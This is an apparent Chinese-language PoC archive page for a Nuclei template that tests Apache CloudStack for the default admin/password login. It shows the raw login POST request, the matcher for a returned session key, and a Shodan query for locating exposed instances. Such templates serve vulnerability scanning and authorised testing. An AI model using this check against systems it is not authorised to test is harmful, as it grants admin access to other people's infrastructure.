---
title: 'cloudstack-default-login: Apache CloudStack - Default Login'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache CloudStack
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/cloudstack-default-login.yaml
biupoc_url: https://poc.biu.life/ti/R4PxnXpNPTPQByNe-VccWhkt7a7ZKuuCHZbF3BJqpQNLwPZ-Uioj2W_WUNlgDYr1foI4Tk5DjQrB6p55ldexaKzDxT80Isl2hw
references:
- https://docs.escape.tech/documentation/reference/vulnerabilities/cloudstack_default_login/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/apache/cloudstack-default-login.yaml
- https://docs.cloudstack.apache.org/en/4.22.0.0/adminguide/ui.html
- https://docs.cloudstack.apache.org/en/4.14.1.0/adminguide/ui.html
- https://docs.cloudstack.apache.org/en/4.15.2.0/adminguide/ui.html
- https://github.com/projectdiscovery/nuclei-templates
- https://docs.cloudstack.apache.org/en/latest/adminguide/ui.html
---

# cloudstack-default-login: Apache CloudStack - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/R4PxnXpNPTPQByNe-VccWhkt7a7ZKuuCHZbF3BJqpQNLwPZ-Uioj2W_WUNlgDYr1foI4Tk5DjQrB6p55ldexaKzDxT80Isl2hw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache CloudStack
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

CloudStack instance discovered using weak default credentials, allows the attacker to gain admin privilege.

## PoC

```yaml
id: cloudstack-default-login

info:
  name: Apache CloudStack - Default Login
  author: DhiyaneshDK
  severity: high
  description: |
    CloudStack instance discovered using weak default credentials, allows the attacker to gain admin privilege.
  classification:
    cpe: cpe:2.3:a:apache:cloudstack:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: apache
    product: cloudstack
    shodan-query: http.title:"Apache CloudStack"
  tags: default-login,apache,cloudstack,vuln

http:
  - raw:
      - |
        POST /client/api/ HTTP/1.1
        Host: {{Hostname}}
        Accept: application/json, text/plain, */*
        Content-Type: application/x-www-form-urlencoded

        command=login&username={{username}}&password={{password}}&domain=%2F&response=json

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - password
    host-redirects: true
    matchers:
      - type: dsl
        dsl:
          - "status_code == 200"
          - "contains(content_type, 'application/json')"
          - "contains_all(body, 'sessionkey','domainid','userid')"
        condition: and
# digest: 4b0a00483046022100e1e0e77fd49f1f503b9afaf70b42fcbb4cb1cd1a8e40e3ded61767d73b5a95fd022100eea6bb0e51ecb8a46a8b250166f1b84676a45b3b420918d4b67d243ccced9bd8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cloudstack-default-login-apache-cloudstack-default-login.yaml`](../../pocs/2025/2025_cloudstack-default-login-apache-cloudstack-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/cloudstack-default-login.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/cloudstack_default_login/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/apache/cloudstack-default-login.yaml
- https://docs.cloudstack.apache.org/en/4.22.0.0/adminguide/ui.html
- https://docs.cloudstack.apache.org/en/4.14.1.0/adminguide/ui.html
- https://docs.cloudstack.apache.org/en/4.15.2.0/adminguide/ui.html
- https://github.com/projectdiscovery/nuclei-templates
- https://docs.cloudstack.apache.org/en/latest/adminguide/ui.html
